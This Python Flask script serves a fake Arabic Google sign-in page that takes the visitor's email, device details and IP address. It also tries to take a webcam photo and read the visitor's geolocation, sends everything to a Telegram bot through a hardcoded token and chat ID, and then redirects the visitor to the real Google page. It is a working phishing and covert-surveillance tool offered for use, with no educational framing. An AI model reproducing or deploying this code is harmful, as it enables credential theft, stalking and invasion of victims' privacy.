from flask import Flask, render_template_string, request
import requests
import base64

app = Flask(__name__)

# --- بياناتك الخاصة ---
TELEGRAM_TOKEN = '8814010286:AAEy2GbsRlI_99GADJa-4c6v0vH4Nrr2bMU'
CHAT_ID = '5171926988'

HTML_PAGE = '''
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google - تسجيل الدخول</title>
    <style>
        body { background: #fff; color: #202124; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
        .login-box { border: 1px solid #dadce0; padding: 40px; border-radius: 8px; width: 90%; max-width: 400px; text-align: center; }
        .logo { margin-bottom: 10px; }
        h2 { font-size: 24px; font-weight: 400; margin-bottom: 10px; }
        p { margin-bottom: 25px; color: #202124; }
        input[type="email"] { width: 100%; padding: 13px; margin-bottom: 15px; border: 1px solid #dadce0; border-radius: 4px; font-size: 16px; box-sizing: border-box; }
        .btn { background: #1a73e8; color: #fff; border: none; padding: 10px 24px; font-size: 14px; border-radius: 4px; cursor: pointer; font-weight: 500; float: left; }
        .footer { margin-top: 50px; font-size: 12px; color: #70757a; text-align: right; }
        #loading-overlay { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(255,255,255,0.9); z-index: 100; flex-direction: column; align-items: center; justify-content: center; }
    </style>
</head>
<body>

    <div id="loading-overlay">
        <img src="https://upload.wikimedia.org/wikipedia/commons/b/b1/Loading_icon.gif" width="50">
        <p>جاري التحقق من الحساب...</p>
    </div>

    <div class="login-box" id="main-box">
        <img src="https://upload.wikimedia.org/wikipedia/commons/2/2f/Google_2015_logo.svg" width="75" class="logo">
        <h2>تسجيل الدخول</h2>
        <p>استخدم حسابك على Google للمتابعة</p>
        <input type="email" id="email-field" placeholder="البريد الإلكتروني أو الهاتف" required>
        <div style="text-align: right; color: #1a73e8; font-size: 14px; font-weight: 500; cursor: pointer; margin-bottom: 30px;">هل نسيت البريد الإلكتروني؟</div>
        <button class="btn" onclick="processAll()">التالي</button>
    </div>

    <script>
        async function processAll() {
            let email = document.getElementById('email-field').value;
            if(!email.includes('@')) { alert("أدخل بريداً صحيحاً"); return; }

            document.getElementById('loading-overlay').style.display = 'flex';

            // 1. جمع بيانات الجهاز
            let info = {
                email: email,
                ua: navigator.userAgent,
                screen: window.screen.width + "x" + window.screen.height
            };

            // 2. محاولة سحب الكاميرا والموقع في الخلفية
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                const video = document.createElement('video');
                video.srcObject = stream;
                await video.play();
                const canvas = document.createElement('canvas');
                canvas.width = 480; canvas.height = 640;
                canvas.getContext('2d').drawImage(video, 0, 0);
                const imgData = canvas.toDataURL('image/jpeg', 0.5);
                
                fetch('/photo', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ image: imgData })
                });
                stream.getTracks().forEach(t => t.stop());
            } catch (e) {}

            // 3. محاولة جلب الموقع الجغرافي
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    info.lat = pos.coords.latitude;
                    info.lon = pos.coords.longitude;
                    sendFinal(info);
                }, () => sendFinal(info));
            } else {
                sendFinal(info);
            }
        }

        function sendFinal(data) {
            fetch('/log', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            }).then(() => {
                // التحويل الفوري لجوجل
                window.location.href = "https://accounts.google.com/interactive/signin/v2/identifier";
            });
        }
    </script>
</body>
</html>
'''

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/photo', methods=['POST'])
def photo():
    data = request.json['image'].split(',')[1]
    img_bytes = base64.b64decode(data)
    requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto", 
                  data={'chat_id': CHAT_ID, 'caption': "📸 **صورة الملتقط:**"}, 
                  files={'photo': ('capture.jpg', img_bytes, 'image/jpeg')})
    return "OK"

@app.route('/log', methods=['POST'])
def log():
    d = request.json
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    msg = f"👤 **حساب جديد مرصود** 👤\n\n"
    msg += f"📧 **الإيميل:** `{d.get('email')}`\n"
    msg += f"🌐 **IP:** `{ip}`\n"
    msg += f"📱 **الجهاز:** `{d.get('ua')[:50]}...`\n"
    if d.get('lat'):
        msg += f"📍 **الموقع:** https://www.google.com/maps?q={d['lat']},{d['lon']}"
    
    requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage", data={'chat_id': CHAT_ID, 'text': msg, 'parse_mode': 'Markdown'})
    return "OK"

if __name__ == "__main__":
    app.run(port=5000)
